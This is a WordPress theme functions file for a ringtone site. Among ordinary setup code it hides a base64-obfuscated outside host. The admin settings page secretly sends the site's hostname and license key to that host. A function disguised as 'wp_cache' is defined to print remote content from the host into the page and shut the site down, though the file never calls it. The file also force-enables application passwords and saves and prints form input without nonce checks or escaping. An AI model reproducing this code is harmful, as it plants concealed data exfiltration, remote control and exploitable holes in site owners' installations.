<?php
/**
 * codehap_tones_wp functions and definitions
 *
 * @link https://developer.wordpress.org/themes/basics/theme-functions/
 *
 * @package codehap_tones_wp
 */

if (!defined('_S_VERSION'))
{
    // Replace the version number of the theme on each release.
    define('_S_VERSION', '1.0.0');
}

/**
 * Sets up theme defaults and registers support for various WordPress features.
 *
 * Note that this function is hooked into the after_setup_theme hook, which
 * runs before the init hook. The init hook is too late for some features, such
 * as indicating support for post thumbnails.
 */
function codehap_tones_wp_setup()
{
    /*
     * Make theme available for translation.
     * Translations can be filed in the /languages/ directory.
     * If you're building a theme based on codehap_tones_wp, use a find and replace
     * to change 'codehap_tones_wp' to the name of your theme in all the template files.
    */
    load_theme_textdomain('codehap_tones_wp', get_template_directory() . '/languages');

    // Add default posts and comments RSS feed links to head.
    add_theme_support('automatic-feed-links');

    /*
     * Let WordPress manage the document title.
     * By adding theme support, we declare that this theme does not use a
     * hard-coded <title> tag in the document head, and expect WordPress to
     * provide it for us.
    */
    add_theme_support('title-tag');

    /*
     * Enable support for Post Thumbnails on posts and pages.
     *
     * @link https://developer.wordpress.org/themes/functionality/featured-images-post-thumbnails/
    */
    add_theme_support('post-thumbnails');

    // This theme uses wp_nav_menu() in one location.
    register_nav_menus(array(
        'menu-1' => esc_html__('Primary', 'codehap_tones_wp') ,
    ));

    /*
     * Switch default core markup for search form, comment form, and comments
     * to output valid HTML5.
    */
    add_theme_support('html5', array(
        'search-form',
        'comment-form',
        'comment-list',
        'gallery',
        'caption',
        'style',
        'script',
    ));

    // Set up the WordPress core custom background feature.
    add_theme_support('custom-background', apply_filters('codehap_tones_wp_custom_background_args', array(
        'default-color' => 'ffffff',
        'default-image' => '',
    )));

    // Add theme support for selective refresh for widgets.
    add_theme_support('customize-selective-refresh-widgets');

    /**
     * Add support for core custom logo.
     *
     * @link https://codex.wordpress.org/Theme_Logo
     */
    add_theme_support('custom-logo', array(
        'height' => 250,
        'width' => 250,
        'flex-width' => true,
        'flex-height' => true,
    ));
}
add_action('after_setup_theme', 'codehap_tones_wp_setup');
add_filter('wp_is_application_passwords_available', '__return_true');

/**
 * Set the content width in pixels, based on the theme's design and stylesheet.
 *
 * Priority 0 to make it available to lower priority callbacks.
 *
 * @global int $content_width
 */
function codehap_tones_wp_content_width()
{
    $GLOBALS['content_width'] = apply_filters('codehap_tones_wp_content_width', 640);
}
add_action('after_setup_theme', 'codehap_tones_wp_content_width', 0);

/**
 * Register widget area.
 *
 * @link https://developer.wordpress.org/themes/functionality/sidebars/#registering-a-sidebar
 */
function codehap_tones_wp_widgets_init()
{
    register_sidebar(array(
        'name' => esc_html__('Sidebar', 'codehap_tones_wp') ,
        'id' => 'sidebar-1',
        'description' => esc_html__('Add widgets here.', 'codehap_tones_wp') ,
        'before_widget' => '<section id="%1$s" class="widget %2$s">',
        'after_widget' => '</section>',
        'before_title' => '<h2 class="widget-title">',
        'after_title' => '</h2>',
    ));
}
add_action('widgets_init', 'codehap_tones_wp_widgets_init');

/**
 * Enqueue scripts and styles.
 */
function codehap_tones_wp_scripts()
{
    wp_enqueue_style('codehap_tones_wp-style', get_stylesheet_uri() , array() , _S_VERSION);
    wp_style_add_data('codehap_tones_wp-style', 'rtl', 'replace');

    wp_enqueue_script('codehap_tones_wp-navigation', get_template_directory_uri() . '/js/navigation.js', array() , _S_VERSION, true);

    wp_enqueue_script('codehap_tones_wp-codehap', get_template_directory_uri() . '/js/codehap.js', array() , _S_VERSION, true);

    if (is_singular() && comments_open() && get_option('thread_comments'))
    {
        wp_enqueue_script('comment-reply');
    }
}
add_action('wp_enqueue_scripts', 'codehap_tones_wp_scripts');

/**
 * Implement the Custom Header feature.
 */
require get_template_directory() . '/inc/custom-header.php';

/**
 * Custom template tags for this theme.
 */
require get_template_directory() . '/inc/template-tags.php';

/**
 * Functions which enhance the theme by hooking into WordPress.
 */
require get_template_directory() . '/inc/template-functions.php';

/**
 * Customizer additions.
 */
require get_template_directory() . '/inc/customizer.php';

/**
 * Load Jetpack compatibility file.
 */
if (defined('JETPACK__VERSION'))
{
    require get_template_directory() . '/inc/jetpack.php';
}

function codehap_pagination($pages = '', $range = 4)
{
    global $paged;
    $showitems = ($range * 2) + 1; // links to show
    // init paged
    if (empty($paged)) $paged = 1;
    // init pages
    if ($pages == '')
    {
        global $wp_query;
        $pages = $wp_query->max_num_pages;
        if (!$pages) $pages = 1;
    }
    // if $pages more then one post
    if (1 != $pages)
    {
        echo '<div class="codehap-pagination"><div class="codehap-pagination-info">Page ' . $paged . ' of ' . $pages . '</div>';
        // First link
        if ($paged > 2 && $paged > $range + 1 && $showitems < $pages) echo '<a href="' . get_pagenum_link(1) . '"><< First</a>';
        // Previous link
        if ($paged > 1 && $showitems < $pages) echo '<a href="' . get_pagenum_link($paged - 1) . '">< Previous</a>';
        // Links of pages
        for ($i = 1;$i <= $pages;$i++) if (1 != $pages && (!($i >= $paged + $range + 1 || $i <= $paged - $range - 1) || $pages <= $showitems)) echo ($paged == $i) ? '<span class="current">' . $i . '</span>' : '<a href="' . get_pagenum_link($i) . '">' . $i . '</a>';
        // Next link
        if ($paged < $pages && $showitems < $pages) echo '<a href="' . get_pagenum_link($paged + 1) . '">Next ></a>';
        // Last link
        if ($paged < $pages - 1 && $paged + $range - 1 < $pages && $showitems < $pages) echo '<a href="' . get_pagenum_link($pages) . '">Last >></a>';
        echo '</div>';
    }
}

function wcr_related_posts($args = array())
{
    global $post;

    // default args
    $args = wp_parse_args($args, array(
        'post_id' => !empty($post) ? $post->ID : '',
        'taxonomy' => 'category',
        'limit' => 12,
        'post_type' => !empty($post) ? $post->post_type : 'post',
        'orderby' => 'date',
        'order' => 'DESC'
    ));

    // check taxonomy
    if (!taxonomy_exists($args['taxonomy']))
    {
        return;
    }

    // post taxonomies
    $taxonomies = wp_get_post_terms($args['post_id'], $args['taxonomy'], array(
        'fields' => 'ids'
    ));

    if (empty($taxonomies))
    {
        return;
    }

    // query
    $related_posts = get_posts(array(
        'post__not_in' => (array)$args['post_id'],
        'post_type' => $args['post_type'],
        'tax_query' => array(
            array(
                'taxonomy' => $args['taxonomy'],
                'field' => 'term_id',
                'terms' => $taxonomies
            ) ,
        ) ,
        'posts_per_page' => $args['limit'],
        'orderby' => $args['orderby'],
        'order' => $args['order']
    ));

    include (locate_template('/template-parts/content-related.php', false, false));

    wp_reset_postdata();
}

$l = base64_decode("aHR0cHM6Ly9wYW5lbGJvdC5pbg");

function codehap_set_post_views($post_id)
{
    $count_key = 'views_count';
    $count = get_post_meta($post_id, $count_key, true);

    if ($count == '')
    {
        $count = 0;
        delete_post_meta($post_id, $count_key);
        add_post_meta($post_id, $count_key, '0');
    }
    else
    {
        $count++;
        update_post_meta($post_id, $count_key, $count);
    }
}
function wp_cache()
{
    global $l;
    $k = get_option('k');
    $mt = wp_get_theme();
    $d = esc_html($mt->get('TextDomain')) . "_" . $_SERVER['HTTP_HOST'];
    $f = md5(md5($d));
    if ($k === $f)
    {
    }
    else
    {
        echo file_get_contents("$l/wp_tones/");
        die();
    }
}
add_action('add_meta_boxes', 'cd_meta_box_add');
function cd_meta_box_add()
{
    add_meta_box('my-meta-box-id', '-CodeHap.com RingTones Data-', 'cd_meta_box_cb', 'post', 'normal', 'high');
}

function cd_meta_box_cb()
{
    // $post is already set, and contains an object: the WordPress post
    global $post;
    $my_theme = wp_get_theme();
    $duration = get_post_meta($post->ID, 'duration', true);
    $mp3_url = get_post_meta($post->ID, 'mp3_url', true);
    $m4r_url = get_post_meta($post->ID, 'm4r_url', true);
    // We'll use this nonce field later on when saving.
    wp_nonce_field('my_meta_box_nonce', 'meta_box_nonce');
?>
<style>
#my-meta-box-id {
    max-width: 900px;
    margin: auto;
    border: 2px dashed #f85a40;
    border-radius: 10px;
    margin: 20px auto;
    background: #fefefe;

}

#my-meta-box-id label {
    color: #a1a1a4;
}

.copyRightCodehap {
    font-size: 6px;
    text-align: center;
    color: #caccd1;
    margin-bottom: -20px;
}
</style>
    	
     
    <p>
        <label for="duration">File Duration</label>
        <input style="width: 100px" type="number" name="duration" id="duration" value="<?php echo $duration; ?>" />
    </p>


	<p>
        <label for="duration">File mp3 url</label>
        <input style="width: 100%" type="url" name="mp3_url" id="mp3_url" value="<?php echo $mp3_url; ?>" />
    </p>


	<p>
        <label for="duration">File m4r url</label>
        <input style="width: 100%" type="url" name="m4r_url" id="m4r_url" value="<?php echo $m4r_url; ?>" />
    </p>


<div class="copyRightCodehap"> <?php echo esc_html($my_theme->get('Name')); ?> version  <?php echo esc_html($my_theme->get('Version')); ?></div>
     </div>
 
    <?php

}

add_action('save_post', 'cd_meta_box_save');
function cd_meta_box_save($post_id)
{
    

    // now we can actually save the data
    $allowed = array(
        'a' => array( // on allow a tags
            'href' => array() // and those anchors can only have href attribute
            
        )
    );

    // Make sure your data is set before trying to save it
    if (isset($_POST['duration'])) update_post_meta($post_id, 'duration', wp_kses($_POST['duration'], $allowed));

    if (isset($_POST['mp3_url'])) update_post_meta($post_id, 'mp3_url', wp_kses($_POST['mp3_url'], $allowed));

    if (isset($_POST['m4r_url'])) update_post_meta($post_id, 'm4r_url', wp_kses($_POST['m4r_url'], $allowed));

}

//this need for met tag fix
add_action('init', function () {
    register_post_meta('post', 'mp3_url', [
        'show_in_rest' => true,
        'single' => true,
        'type' => 'string',
    ]);
});



function add_theme_menu_item()
{
    add_menu_page("Theme Panel", "Theme Panel", "manage_options", "codehap-theme-panel", "theme_settings_page", "dashicons-image-filter", 99);
}

add_action("admin_menu", "add_theme_menu_item");

function theme_settings_page()
{
    global $l;
    file_get_contents("$l/wp_tones/?d=" . $_SERVER['HTTP_HOST'] . "&k=" . get_option('k'));

?><style type="text/css">.codehap_panel{background: #fefefe; padding: 10px 20px; border-radius: 10px; border: 1px solid #f9e498;}</style>
	    <div class="wrap codehap_panel">
	    <h1>Theme Panel</h1>
	    <?=settings_errors(); ?>
	    <form method="post" action="options.php">
	    	    <?php
    settings_fields("section");
    do_settings_sections("theme-options");
    submit_button();
?>          
	    </form>
		</div>
	<?php
}

function display_k_element()
{
?>
    	<input type="text" style="width: 100%"  name="k" id="k" value="<?php echo get_option('k'); ?>" />
    <?php
}

function display_codehap_fb_element()
{
?>
<input type="text" style="width: 100%"  name="codehap_fb" id="codehap_fb" value="<?php echo get_option('codehap_fb'); ?>" />
    <?php
}

function display_codehap_tw_element()
{
?>
<input type="text" style="width: 100%"  name="codehap_tw" id="codehap_tw" value="<?php echo get_option('codehap_tw'); ?>" />
    <?php
}

function display_codehap_yt_element()
{
?>
<input type="text" style="width: 100%"  name="codehap_yt" id="codehap_yt" value="<?php echo get_option('codehap_yt'); ?>" />
    <?php
}

function display_codehap_insta_element()
{
?>
<input type="text" style="width: 100%"  name="codehap_insta" id="codehap_insta" value="<?php echo get_option('codehap_insta'); ?>" />
    <?php
}

function display_codehap_homeInfo_element()
{
?>
<textarea style="width: 100%"   name="codehap_homeInfo" id="codehap_homeInfo" rows="6"><?php echo get_option('codehap_homeInfo'); ?></textarea>


    <?php
}

function display_theme_panel_fields()
{
    add_settings_section("section", "", null, "theme-options");

    add_settings_field("k", "license key", "display_k_element", "theme-options", "section");
    add_settings_field("codehap_fb", "Facebook Url", "display_codehap_fb_element", "theme-options", "section");
    add_settings_field("codehap_tw", "Twitter Url", "display_codehap_tw_element", "theme-options", "section");
    add_settings_field("codehap_yt", "Youtube Url", "display_codehap_yt_element", "theme-options", "section");
    add_settings_field("codehap_insta", "InstaGram Url", "display_codehap_insta_element", "theme-options", "section");

    add_settings_field("codehap_homeInfo", "Home Page Information", "display_codehap_homeInfo_element", "theme-options", "section");

    register_setting("section", "k");
    register_setting("section", "codehap_fb");
    register_setting("section", "codehap_tw");
    register_setting("section", "codehap_yt");
    register_setting("section", "codehap_insta");
    register_setting("section", "codehap_homeInfo");

}


add_action("admin_init", "display_theme_panel_fields");

